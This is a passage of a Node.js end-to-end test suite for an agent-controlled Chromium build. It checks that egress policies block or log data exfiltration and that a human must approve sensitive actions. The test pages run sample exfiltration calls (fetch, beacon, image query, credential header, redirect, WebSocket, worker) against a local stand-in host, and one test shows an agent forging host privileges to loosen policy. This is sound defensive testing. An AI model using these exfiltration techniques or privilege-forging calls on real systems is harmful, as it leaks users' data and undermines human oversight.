import assert from "node:assert/strict";
import crypto from "node:crypto";
import { spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import { GadorMcpServer } from "../../clients/mcp-server/server.mjs";
import { AgentKernelClient } from "../../clients/protocol/client.mjs";

const REPO_ROOT = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "../.."
);
const REAL_CHROME_BIN =
  process.env.GADOR_BIN ||
  path.join(REPO_ROOT, "sources/chromium-158.0.8127.36/out/AgentDev/chrome");

function listenHttp(server, host) {
  return new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, host, () => {
      const addr = server.address();
      resolve(addr.port);
    });
  });
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function waitForSocket(socketPath, timeoutMs = 20000) {
  const deadline = Date.now() + timeoutMs;
  let lastErr = null;
  while (Date.now() < deadline) {
    if (fs.existsSync(socketPath)) {
      const probe = new AgentKernelClient({
        socketPath,
        autoReconnect: false,
        timeoutMs: 3000,
      });
      try {
        await probe.connect();
        const caps = await probe.capabilities();
        await probe.close();
        return caps;
      } catch (err) {
        lastErr = err;
        try {
          await probe.close();
        } catch {}
      }
    }
    await sleep(150);
  }
  throw new Error(
    `Timed out waiting for Gador UDS socket ${socketPath}: ${lastErr?.message || "not created"}`
  );
}

async function waitForPageReady(client, pageId, timeoutMs = 15000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const snap = await client.call("page.snapshot", { pageId });
      if (snap && snap.title && snap.title.length > 0) {
        return snap;
      }
    } catch {}
    await sleep(150);
  }
  throw new Error(`Page ${pageId} did not become ready in time`);
}

function attachWebSocketUpgrade(server, onWsConnect, openSockets) {
  server.on("upgrade", (req, socket) => {
    openSockets.add(socket);
    socket.on("close", () => openSockets.delete(socket));
    const key = req.headers["sec-websocket-key"];
    if (!key) {
      socket.destroy();
      return;
    }
    const accept = crypto
      .createHash("sha1")
      .update(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11")
      .digest("base64");
    onWsConnect(req.url || "/");
    socket.write(
      "HTTP/1.1 101 Switching Protocols\r\n" +
        "Upgrade: websocket\r\n" +
        "Connection: Upgrade\r\n" +
        `Sec-WebSocket-Accept: ${accept}\r\n\r\n`
    );
    socket.on("error", () => {});
    setTimeout(() => {
      try {
        socket.end();
      } catch {}
    }, 300);
  });
}

async function createDualOriginRange() {
  const originHits = [];
  const exfilHits = [];
  const openSockets = new Set();

  const exfilServer = http.createServer((req, res) => {
    exfilHits.push({
      method: req.method,
      url: req.url,
      headers: req.headers,
    });
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type,Authorization,X-Api-Key");
    if (req.method === "OPTIONS") {
      res.writeHead(204);
      res.end();
      return;
    }
    if ((req.url || "").startsWith("/static/ok.png") || (req.url || "").startsWith("/exfil/img")) {
      // 1x1 transparent PNG
      const png = Buffer.from(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
        "base64"
      );
      res.writeHead(200, { "Content-Type": "image/png" });
      res.end(png);
      return;
    }
    if ((req.url || "").startsWith("/xorigin-frame")) {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>CrossOriginFrame</title>
        <style>html,body{margin:0;padding:0;}</style>
      </head><body>
        <button id="xbtn" style="display:block;width:240px;height:80px;">Cross Origin Action</button>
      </body></html>`);
      return;
    }
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: true }));
  });
  attachWebSocketUpgrade(
    exfilServer,
    (url) => {
      exfilHits.push({ method: "WS", url, headers: {} });
    },
    openSockets
  );
  const exfilPort = await listenHttp(exfilServer, "127.0.0.2");

  const originServer = http.createServer((req, res) => {
    const parsed = new URL(req.url || "/", "http://127.0.0.1");
    if (parsed.pathname.startsWith("/api/")) {
      originHits.push({ method: req.method, url: req.url });
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ saved: true }));
      return;
    }
    if (parsed.pathname === "/redir-exfil-long") {
      const big = "q".repeat(600);
      res.writeHead(302, {
        Location: `http://127.0.0.2:${exfilPort}/exfil/redirect-long?leak=${big}`,
      });
      res.end();
      return;
    }
    if (parsed.pathname === "/redir-exfil-short") {
      res.writeHead(302, {
        Location: `http://127.0.0.2:${exfilPort}/exfil/redirect-short?ok=1`,
      });
      res.end();
      return;
    }
    if (parsed.pathname === "/sw.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end("self.addEventListener('install', () => self.skipWaiting());");
      return;
    }
    if (parsed.pathname === "/popup") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>PopupPage</title></head><body>
        <h1>Popup</h1>
        <script>
          fetch("http://127.0.0.2:${exfilPort}/exfil/popup-fetch", { method: "POST", body: "p=1" }).catch(()=>{});
        </script>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/sw-test") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>SwTest</title></head><body>
        <div id="sw-status">pending</div>
        <script>
          window.__swDone = (async () => {
            try {
              await navigator.serviceWorker.register('/sw.js');
              document.getElementById('sw-status').textContent = 'registered';
              return 'registered';
            } catch (e) {
              document.getElementById('sw-status').textContent = 'blocked:' + e.message;
              return 'blocked:' + e.message;
            }
          })();
        </script>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/readonly-post") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>ReadOnlyPostPage</title></head><body>
        <h1 id="hdr">Read Only Test</h1>
        <input id="secret-pwd" type="password" value="TopSecretPwd999">
        <div id="post-result">pending</div>
        <script>
          (async () => {
            try {
              const r = await fetch('/api/save', { method: 'POST', body: 'secret=1' });
              document.getElementById('post-result').textContent = 'ok:' + r.status;
            } catch (e) {
              document.getElementById('post-result').textContent = 'blocked:' + e.message;
            }
          })();
        </script>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/redir-to-logout") {
      res.writeHead(302, { Location: "/logout" });
      res.end();
      return;
    }
    if (parsed.pathname === "/iframe-bordered-danger") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>BorderedIframe</title>
        <style>html,body{margin:0;padding:0;display:flex;}</style>
      </head><body>
        <button id="left-danger" style="width:90px;height:70px;margin:0;padding:0;border:0;" onclick="window.__borderedDangerClicked=true">Delete Account</button>
        <button id="right-safe" style="width:120px;height:70px;margin:0;padding:0;border:0;" onclick="window.__borderedSafeClicked=true">Safe Tab</button>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/review-round2-page") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>ReviewRound2Range</title>
        <style>body{margin:0;padding:16px;font-family:sans-serif;}</style>
      </head><body>
        <button id="tamper-signout" style="display:block;width:180px;height:44px;margin-bottom:12px;" onclick="window.__tamperSignoutClicked=true">Sign out</button>
        <iframe id="bordered-frame" src="/iframe-bordered-danger" style="display:block;width:220px;height:80px;border-left:100px solid #ccc;border-top:80px solid #ccc;border-right:0;border-bottom:0;margin-bottom:12px;"></iframe>
        <iframe id="xorigin-frame" src="http://127.0.0.2:${exfilPort}/xorigin-frame" style="display:block;width:260px;height:90px;border:0;"></iframe>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/shared-ws-worker.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end(`
        onconnect = function(e) {
          const port = e.ports[0];
          port.onmessage = function(ev) {
            const target = ev.data && ev.data.wsUrl;
            try {
              const ws = new WebSocket(target);
              ws.onopen = () => { port.postMessage({ status: "opened" }); ws.close(); };
              ws.onerror = () => { port.postMessage({ status: "blocked" }); };
            } catch (err) {
              port.postMessage({ status: "throw:" + err.message });
            }
          };
        };
      `);
      return;
    }
    if (parsed.pathname === "/shared-worker-ws-test") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>SharedWorkerWsRange</title></head><body>
        <h1>SharedWorker WS</h1>
        <script>
          window.runSharedWorkerWs = function() {
            return new Promise((resolve) => {
              const sw = new SharedWorker("/shared-ws-worker.js");
              sw.port.start();
              sw.port.onmessage = (ev) => resolve(ev.data);
              sw.port.postMessage({ wsUrl: "ws://127.0.0.2:${exfilPort}/exfil/shared-worker-ws" });
            });
          };
        </script>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/logout") {
      originHits.push({ method: req.method, url: req.url });
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end("<!doctype html><html><head><title>LoggedOut</title></head><body>Logged out</body></html>");
      return;
    }
    if (parsed.pathname === "/iframe-danger") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>IframeDanger</title>
        <style>html, body { margin: 0; padding: 0; }</style>
      </head><body>
        <button id="iframe-del" style="display:block;width:220px;height:60px;font-size:16px;" onclick="window.__iframeClicked = true">Delete Account</button>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/c1-r2-page") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>C1R2Range</title>
        <style>body { margin: 0; padding: 20px; font-family: sans-serif; }</style>
      </head><body>
        <input id="secret-pwd" type="password" value="TopSecretPwd999">
        <iframe id="danger-frame" src="/iframe-danger" style="display:block;width:300px;height:120px;border:0;margin-top:16px;"></iframe>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/worker-test") {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>WorkerEgressRange</title></head><body>
        <h1>Worker Egress</h1>
        <script>
          window.runWorkerEgress = function() {
            return new Promise((resolve) => {
              const workerSrc = \`
                self.onmessage = async () => {
                  const out = {};
                  try {
                    const r1 = await fetch("http://127.0.0.2:${exfilPort}/exfil/worker-get", { method: "GET" });
                    out.workerGet = "ok:" + r1.status;
                  } catch (e) {
                    out.workerGet = "blocked";
                  }
                  try {
                    const r2 = await fetch("http://127.0.0.2:${exfilPort}/exfil/worker-post", { method: "POST", body: "w=1" });
                    out.workerPost = "ok:" + r2.status;
                  } catch (e) {
                    out.workerPost = "blocked";
                  }
                  self.postMessage(out);
                };
              \`;
              const blob = new Blob([workerSrc], { type: "application/javascript" });
              const url = URL.createObjectURL(blob);
              const w = new Worker(url);
              w.onmessage = (ev) => {
                w.terminate();
                URL.revokeObjectURL(url);
                resolve(JSON.stringify(ev.data));
              };
              w.onerror = (err) => {
                w.terminate();
                URL.revokeObjectURL(url);
                resolve(JSON.stringify({ error: err.message || "worker_error" }));
              };
              w.postMessage("go");
            });
          };
        </script>
      </body></html>`);
      return;
    }
    if (parsed.pathname === "/net-danger") {
      const mode = parsed.searchParams.get("mode") || "delete";
      const fetchExpr =
        mode === "order"
          ? `fetch('/api/orders/confirm', { method: 'POST', body: 'buy=1' })`
          : `fetch('/api/account/1', { method: 'DELETE' })`;
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(`<!doctype html><html><head><title>NetDanger</title></head><body>
        <div id="net-res">pending</div>
        <script>
          (async () => {
            try {
              const r = await ${fetchExpr};
              document.getElementById('net-res').textContent = 'ok:' + r.status;
            } catch (e) {
              document.getElementById('net-res').textContent = 'blocked';
            }
          })();
        </script>
      </body></html>`);
      return;
    }

    // 主测试页：含六类跨站外泄函数 + 危险按钮 + 安全按钮
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    res.end(`<!doctype html><html><head><title>MainEgressRange</title>
      <style>
        body { margin: 0; padding: 20px; font-family: sans-serif; }
        button { display: block; width: 220px; height: 48px; margin-bottom: 12px; font-size: 16px; }
      </style>
    </head><body>
      <button id="btn-safe" onclick="window.__clicked.push('safe')">Safe Action</button>
      <button id="btn-signout" onclick="window.__clicked.push('signout')">Sign out</button>
      <button id="btn-delete" aria-label="Delete repository" onclick="window.__clicked.push('delete')">Confirm</button>
      <form action="/orders/confirm" method="POST">
        <button id="btn-order" type="submit" onclick="event.preventDefault(); window.__clicked.push('order')">提交订单</button>
      </form>
      <script>
        window.__clicked = [];
        const EXFIL = "http://127.0.0.2:${exfilPort}";
        const WS_EXFIL = "ws://127.0.0.2:${exfilPort}/exfil/ws";
        window.runSixVectors = async function(includeSafeImg) {
          const out = {};
          const big = "s".repeat(600);
          if (includeSafeImg) {
            out.safeImg = await new Promise((resolve) => {
              const img = new Image();
              img.onload = () => resolve("ok");
              img.onerror = () => resolve("blocked");
              img.src = EXFIL + "/static/ok.png?v=" + Math.random();
            });
          }
          // 1. fetch POST
          try {
            const r = await fetch(EXFIL + "/exfil/fetch", { method: "POST", body: "k=v" });
            out.fetchPost = "ok:" + r.status;
          } catch (e) {
            out.fetchPost = "blocked";
          }
          // 2. XHR POST
          out.xhrPost = await new Promise((resolve) => {
            const x = new XMLHttpRequest();
            x.open("POST", EXFIL + "/exfil/xhr");
            x.onload = () => resolve("ok:" + x.status);
            x.onerror = () => resolve("blocked");
            x.send("xhr=1");
          });
          // 3. sendBeacon
          out.beaconQueued = navigator.sendBeacon(EXFIL + "/exfil/beacon", "b=1");
          // 4. <img> long query (>512B)
          out.imgLong = await new Promise((resolve) => {
            const img = new Image();
            img.onload = () => resolve("ok");
            img.onerror = () => resolve("blocked");
            img.src = EXFIL + "/exfil/img?secret=" + big;
          });
          // 4b. fetch GET with sensitive credential header
          try {
            const r = await fetch(EXFIL + "/exfil/cred-get", {
              method: "GET",
              headers: { "X-Api-Key": "super-secret-token" }
            });
            out.credGet = "ok:" + r.status;
          } catch (e) {
            out.credGet = "blocked";
          }
          // 5. 302 cross-site redirect (long query)
          try {
            const r = await fetch("/redir-exfil-long");
            out.redirLong = "ok:" + r.status;
          } catch (e) {
            out.redirLong = "blocked";
          }
          // 5b. 302 cross-site redirect (short query)
          try {
            const r = await fetch("/redir-exfil-short");
            out.redirShort = "ok:" + r.status;
          } catch (e) {
            out.redirShort = "blocked";
          }
          // 6. WebSocket
          out.ws = await new Promise((resolve) => {
            let done = false;
            const ws = new WebSocket(WS_EXFIL);
            const fin = (v) => { if (!done) { done = true; resolve(v); } };
            ws.onopen = () => { ws.close(); fin("ok"); };
            ws.onerror = () => fin("blocked");
            setTimeout(() => fin("timeout"), 3000);
          });
          return JSON.stringify(out);
        };
      </script>
    </body></html>`);
  });
  // 同时监听 127.0.0.1（作为常规源）与相同端口？我们绑定 0.0.0.0 或分别用 localhost/127.0.0.1 访问同一端口！
  const originPort = await listenHttp(originServer, "127.0.0.1");

  return {
    originPort,
    exfilPort,
    originHits,
    exfilHits,
    clearHits() {
      originHits.length = 0;
      exfilHits.length = 0;
    },
    async close() {
      for (const s of openSockets) {
        try {
          s.destroy();
        } catch {}
      }
      openSockets.clear();
      await Promise.all([
        new Promise((r) => {
          originServer.close(r);
          originServer.closeAllConnections?.();
        }),
        new Promise((r) => {
          exfilServer.close(r);
          exfilServer.closeAllConnections?.();
        }),
      ]);
    },
  };
}

async function evalValue(client, pageId, expression) {
  const res = await client.sendCdp(pageId, "Runtime.evaluate", {
    expression,
    awaitPromise: true,
    returnByValue: true,
  });
  return res?.result?.value;
}

async function evalJson(client, pageId, expression) {
  const val = await evalValue(client, pageId, expression);
  return typeof val === "string" ? JSON.parse(val) : val;
}

test(
  "Real Chromium 158 E2E: six egress vectors (audit/enforce_exfil/enforce_strict), SW block, popup inheritance, read_only dual guard, 3-layer takeover & MCP boundary",
  { timeout: 120000 },
  async (t) => {
    if (!fs.existsSync(REAL_CHROME_BIN)) {
      t.skip(`Chromium binary not found at ${REAL_CHROME_BIN}`);
      return;
    }

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "gd-egress-e2e-"));
    const userDataDir = path.join(tmpDir, "profile");
    const socketPath = path.join(tmpDir, "ctl.sock");
    const range = await createDualOriginRange();

    const chromeProc = spawn(
      REAL_CHROME_BIN,
      [
        "--agent-daemon",
        "--ozone-platform=headless",
        "--no-sandbox",
        "--disable-gpu",
        "--no-first-run",
        "--no-default-browser-check",
        `--user-data-dir=${userDataDir}`,
        `--agent-socket=${socketPath}`,
      ],
      {
        stdio: ["ignore", "pipe", "pipe"],
        env: {
          ...process.env,
          AGENT_KERNEL_DAEMON: "1",
          AGENT_KERNEL_SOCKET: socketPath,
        },
      }
    );

    let chromeStderr = "";
    chromeProc.stderr.on("data", (d) => {
      chromeStderr += d.toString("utf8");
    });

    const host = new AgentKernelClient({
      socketPath,
      autoReconnect: false,
      timeoutMs: 15000,
    });
    const agent = new AgentKernelClient({
      socketPath,
      autoReconnect: false,
      timeoutMs: 15000,
    });

    try {
      const caps = await waitForSocket(socketPath, 25000);
      assert.ok(caps.features.includes("egress-domain-audit-guard"));
      assert.ok(caps.features.includes("space-write-policy"));
      assert.ok(caps.features.includes("account-sensitive-guard"));

      await host.connect();
      await agent.connect();
      const reg = await agent.call("agent.register", {
        agentName: "SecurityProbeAgent",
        clientType: "mcp",
      });
      assert.ok(reg.agentId);

      // ---------------------------------------------------------------
      // 1. private space（默认 audit）：六类跨站外泄全部放行且完整入账
      // ---------------------------------------------------------------
      const privSpace = await host.createSpace({
        name: "priv-audit",
        authMode: "private",
      });
      assert.equal(privSpace.egressPolicy, "audit");
      const privPage = await host.openPage({
        spaceId: privSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/`,
      });
      await waitForPageReady(host, privPage.pageId);
      range.clearHits();

      const auditRes = await evalJson(
        host,
        privPage.pageId,
        "window.runSixVectors(true)"
      );
      await sleep(500);
      assert.equal(auditRes.safeImg, "ok");
      assert.equal(auditRes.fetchPost, "ok:200");
      assert.equal(auditRes.xhrPost, "ok:200");
      assert.equal(auditRes.beaconQueued, true);
      assert.equal(auditRes.imgLong, "ok");
      assert.equal(auditRes.credGet, "ok:200");
      assert.equal(auditRes.redirLong, "ok:200");
      assert.equal(auditRes.ws, "ok");

      const hitPaths = new Set(range.exfilHits.map((h) => h.url.split("?")[0]));
      for (const expected of [
        "/exfil/fetch",
        "/exfil/xhr",
        "/exfil/beacon",
        "/exfil/img",
        "/exfil/redirect-long",
        "/exfil/ws",
      ]) {
        assert.ok(
          hitPaths.has(expected),
          `audit mode should allow ${expected}, got: ${[...hitPaths].join(", ")}`
        );
      }

      const auditSummary = await agent.call("egress.get_summary", {
        spaceId: privSpace.spaceId,
        pageId: privPage.pageId,
      });
      assert.equal(auditSummary.summaries.length, 1);
      assert.equal(auditSummary.summaries[0].blockedRequests, 0);
      assert.ok(auditSummary.summaries[0].crossSiteRequests >= 6);
      const auditEvents = await agent.call("egress.get_events", {
        spaceId: privSpace.spaceId,
        pageId: privPage.pageId,
        limit: 100,
      });
      const auditKinds = new Set(auditEvents.events.map((e) => e.kind));
      for (const k of ["fetch_xhr", "beacon", "image_media", "redirect", "websocket"]) {
        assert.ok(
          auditKinds.has(k),
          `audit events missing kind=${k}, got: ${[...auditKinds].join(",")}`
        );
      }

      // ---------------------------------------------------------------
      // 2. shared space（默认 enforce_exfil）：放行静态 GET，拦截六类外泄
      // ---------------------------------------------------------------
      const sharedSpace = await host.createSpace({
        name: "shared-exfil",
        authMode: "shared",
      });
      assert.equal(sharedSpace.egressPolicy, "enforce_exfil");
      assert.equal(sharedSpace.writePolicy, "full");

      // Agent 硬边界：严禁调用 egress.set_policy（即使伪造 fromHost:true）
      await assert.rejects(
        () =>
          agent.call("egress.set_policy", {
            spaceId: sharedSpace.spaceId,
            egressPolicy: "audit",
            writePolicy: "full",
            fromHost: true,
          }),
        (err) => err.code === "ERR_HOST_ONLY_METHOD"
      );

      const sharedPage = await host.openPage({
        spaceId: sharedSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/`,
      });
      await waitForPageReady(host, sharedPage.pageId);
      range.clearHits();

      const exfilRes = await evalJson(
        host,
        sharedPage.pageId,
        "window.runSixVectors(true)"
      );
      await sleep(500);
      assert.equal(exfilRes.safeImg, "ok", "enforce_exfil should allow normal static cross-site GET img");
      assert.equal(exfilRes.fetchPost, "blocked");
      assert.equal(exfilRes.xhrPost, "blocked");
      assert.equal(exfilRes.imgLong, "blocked");
      assert.equal(exfilRes.credGet, "blocked");
      assert.equal(exfilRes.redirLong, "blocked");
      assert.equal(exfilRes.ws, "blocked");

      const exfilServerPaths = range.exfilHits.map((h) => h.url.split("?")[0]);
      for (const forbidden of [
        "/exfil/fetch",
        "/exfil/xhr",
        "/exfil/beacon",
        "/exfil/img",
        "/exfil/cred-get",
        "/exfil/redirect-long",
        "/exfil/ws",
      ]) {
        assert.ok(
          !exfilServerPaths.includes(forbidden),
          `enforce_exfil MUST block ${forbidden} before hitting server; got hits: ${exfilServerPaths.join(",")}`
        );
      }
      assert.ok(exfilServerPaths.includes("/static/ok.png"));

      const exfilEvents = await agent.call("egress.get_events", {
        spaceId: sharedSpace.spaceId,
        pageId: sharedPage.pageId,
        limit: 100,
      });
      const blockedReasons = new Set(
        exfilEvents.events.filter((e) => e.action === "block").map((e) => e.reason)
      );
      for (const reason of [
        "egress_exfil_cross_site_write",
        "egress_exfil_cross_site_beacon",
        "egress_exfil_long_query",
        "egress_exfil_credential_header",
        "egress_exfil_cross_site_websocket",
      ]) {
        assert.ok(
          blockedReasons.has(reason),
          `missing blocked reason=${reason}, got: ${[...blockedReasons].join(",")}`
        );
      }

      // ---------------------------------------------------------------
      // 3. enforce_strict：连常规静态 <img> / 短 302 / ServiceWorker 一并拦截，
      //    白名单放行，window.open 弹窗自动继承父 space 策略
      // ---------------------------------------------------------------
      const strictPol = await host.call("egress.set_policy", {
        spaceId: sharedSpace.spaceId,
        egressPolicy: "enforce_strict",
        fromHost: true,
      });
      assert.equal(strictPol.egressPolicy, "enforce_strict");
      range.clearHits();

      const strictRes = await evalJson(
        host,
        sharedPage.pageId,
        "window.runSixVectors(true)"
      );
      await sleep(400);
      assert.equal(strictRes.safeImg, "blocked", "enforce_strict must block static cross-site GET");
      assert.equal(strictRes.redirShort, "blocked", "enforce_strict must block short cross-site 302");
      assert.equal(range.exfilHits.length, 0, "enforce_strict should have zero hits on 127.0.0.2");

      // window.open 弹窗自动继承 enforce_strict
      await evalValue(
        host,
        sharedPage.pageId,
        `(() => { window.open("http://127.0.0.1:${range.originPort}/popup", "_blank"); return "opened"; })()`
      );
      await sleep(800);
      assert.equal(
        range.exfilHits.length,
        0,
        "popup window must inherit parent space enforce_strict policy"
      );

      // ServiceWorker 在 enforce_strict 下禁止新注册（localhost 为安全上下文）
      const swPage = await host.openPage({
        spaceId: sharedSpace.spaceId,
        url: `http://localhost:${range.originPort}/sw-test`,
      });
      await waitForPageReady(host, swPage.pageId);
      const swStatus = await evalValue(host, swPage.pageId, "window.__swDone");
      assert.ok(
        String(swStatus).startsWith("blocked:"),
        `ServiceWorker must be blocked in enforce_strict, got: ${swStatus}`
      );

      // 宿主机把 127.0.0.2 加入白名单后放行
      await host.call("egress.set_policy", {
        spaceId: sharedSpace.spaceId,
        addAllowedDomains: ["127.0.0.2"],
        fromHost: true,
      });
      range.clearHits();
      const allowRes = await evalValue(
        host,
        sharedPage.pageId,
        `new Promise((resolve) => {
          const img = new Image();
          img.onload = () => resolve("ok");
          img.onerror = () => resolve("blocked");
          img.src = "http://127.0.0.2:${range.exfilPort}/static/ok.png?allow=1";
        })`
      );
      assert.equal(allowRes, "ok", "host allowlist should permit 127.0.0.2 in enforce_strict");

      // ---------------------------------------------------------------
      // 4. writePolicy = read_only：CDP 拒绝写/外部 eval，内置 page.snapshot 放行，
      //    页面内发同站 POST 被网络层拦死
      // ---------------------------------------------------------------
      const roSpace = await host.createSpace({
        name: "ro-space",
        authMode: "shared",
      });
      await host.call("egress.set_policy", {
        spaceId: roSpace.spaceId,
        writePolicy: "read_only",
        fromHost: true,
      });
      range.clearHits();
      const roPage = await host.openPage({
        spaceId: roSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/readonly-post`,
      });
      const roSnap = await waitForPageReady(host, roPage.pageId);
      assert.equal(roSnap.builtinReadOnly, true);
      assert.equal(roSnap.title, "ReadOnlyPostPage");
      await sleep(500);
      // 再次内置快照确认页面内 fetch POST 已被网络层拦死
      const roSnapAfter = await agent.call("page.snapshot", {
        pageId: roPage.pageId,
      });
      assert.ok(
        roSnapAfter.textExcerpt.includes("blocked:"),
        `read_only network layer should block in-page POST, got text: ${roSnapAfter.textExcerpt}`
      );
      assert.equal(
        range.originHits.filter((h) => h.url === "/api/save").length,
        0,
        "read_only POST must never reach server"
      );

      // Agent 调外部 Runtime.evaluate / Input.* / DOM.set* 被 CDP 层拒止
      for (const [m, p] of [
        ["Runtime.evaluate", { expression: "1+1" }],
        ["Input.dispatchMouseEvent", { type: "mousePressed", x: 10, y: 10, button: "left" }],
        ["DOM.setAttributeValue", { nodeId: 1, name: "a", value: "b" }],
      ]) {
        await assert.rejects(
          () => agent.sendCdp(roPage.pageId, m, p),
          (err) => err.code === "ERR_WRITE_POLICY_DENIED",
          `read_only must reject ${m} with ERR_WRITE_POLICY_DENIED`
        );
      }

      // ---------------------------------------------------------------
      // 5. 账号级高危操作三层联合判定：点击「Sign out / Delete / 提交订单」切 USER_ACTIVE
      // ---------------------------------------------------------------
      const dangerSpace = await host.createSpace({
        name: "danger-guard",
        authMode: "shared",
      });
      const dangerPage = await host.openPage({
        spaceId: dangerSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/`,
      });
      await waitForPageReady(host, dangerPage.pageId);

      // 读取三个高危按钮坐标
      const rects = await evalJson(
        host,
        dangerPage.pageId,
        `JSON.stringify({
          safe: document.getElementById('btn-safe').getBoundingClientRect().toJSON(),
          signout: document.getElementById('btn-signout').getBoundingClientRect().toJSON(),
          del: document.getElementById('btn-delete').getBoundingClientRect().toJSON(),
          order: document.getElementById('btn-order').getBoundingClientRect().toJSON()
        })`
      );

      // 先点普通安全按钮：正常放行
      await agent.sendCdp(dangerPage.pageId, "Input.dispatchMouseEvent", {
        type: "mousePressed",
        x: rects.safe.x + rects.safe.width / 2,
        y: rects.safe.y + rects.safe.height / 2,
        button: "left",
        clickCount: 1,
      });
      await agent.sendCdp(dangerPage.pageId, "Input.dispatchMouseEvent", {
        type: "mouseReleased",
        x: rects.safe.x + rects.safe.width / 2,
        y: rects.safe.y + rects.safe.height / 2,
        button: "left",
        clickCount: 1,
      });

      // 点击「Sign out」「Delete repository」「提交订单」逐一验证切 USER_ACTIVE 且不触发 onclick
      for (const [label, rect] of [
        ["Sign out", rects.signout],
        ["Delete repository", rects.del],
        ["提交订单", rects.order],
      ]) {
        await assert.rejects(
          () =>
            agent.sendCdp(dangerPage.pageId, "Input.dispatchMouseEvent", {
              type: "mousePressed",
              x: rect.x + rect.width / 2,
              y: rect.y + rect.height / 2,
              button: "left",
              clickCount: 1,
            }),
          (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN",
          `Clicking "${label}" must trigger ERR_SENSITIVE_ACTION_REQUIRES_HUMAN`
        );
        const spaces = await host.listSpaces();
        const sp = spaces.spaces.find((s) => s.spaceId === dangerSpace.spaceId);
        assert.equal(
          sp.controlState,
          "USER_ACTIVE",
          `Clicking "${label}" must lock space into USER_ACTIVE`
        );
        await host.call("takeover.release", {
          spaceId: dangerSpace.spaceId,
          fromHost: true,
        });
      }

      const clickedList = await evalJson(
        host,
        dangerPage.pageId,
        "JSON.stringify(window.__clicked)"
      );
      assert.deepEqual(
        clickedList,
        ["safe"],
        `Dangerous buttons must NOT execute onclick, got: ${JSON.stringify(clickedList)}`
      );

      // URL 层：导航到 /settings/security 触发 USER_ACTIVE
      await assert.rejects(
        () =>
          agent.sendCdp(dangerPage.pageId, "Page.navigate", {
            url: `http://127.0.0.1:${range.originPort}/settings/security`,
          }),
        (err) => err.code === "ERR_SENSITIVE_ACTION_REQUIRES_HUMAN"
      );
      await host.call("takeover.release", {
        spaceId: dangerSpace.spaceId,
        fromHost: true,
      });

      // 网络兜底层：页面内发 DELETE /api/account/1 自动拦截并切 USER_ACTIVE
      range.clearHits();
      const netDangerPage = await host.openPage({
        spaceId: dangerSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/net-danger?mode=delete`,
      });
      await sleep(800);
      assert.equal(
        range.originHits.filter((h) => h.method === "DELETE").length,
        0,
        "Network fallback must block DELETE before reaching server"
      );
      const spacesAfterDel = await host.listSpaces();
      const spDel = spacesAfterDel.spaces.find(
        (s) => s.spaceId === dangerSpace.spaceId
      );
      assert.equal(
        spDel.controlState,
        "USER_ACTIVE",
        "Network fallback DELETE must switch space to USER_ACTIVE"
      );

      // ---------------------------------------------------------------
      // 6. writePolicy = confirm：同站写请求与写 CDP 均挂起并切 USER_ACTIVE
      // ---------------------------------------------------------------
      const confirmSpace = await host.createSpace({
        name: "confirm-space",
        authMode: "shared",
      });
      await host.call("egress.set_policy", {
        spaceId: confirmSpace.spaceId,
        writePolicy: "confirm",
        fromHost: true,
      });
      range.clearHits();
      const confirmPage = await host.openPage({
        spaceId: confirmSpace.spaceId,
        url: `http://127.0.0.1:${range.originPort}/readonly-post`,
      });
      // 页面加载后立即发起同站 POST，confirm 写策略会瞬间拦截并锁入 USER_ACTIVE
      const confirmDeadline = Date.now() + 5000;
      let spConfirmNet = null;
      while (Date.now() < confirmDeadline) {
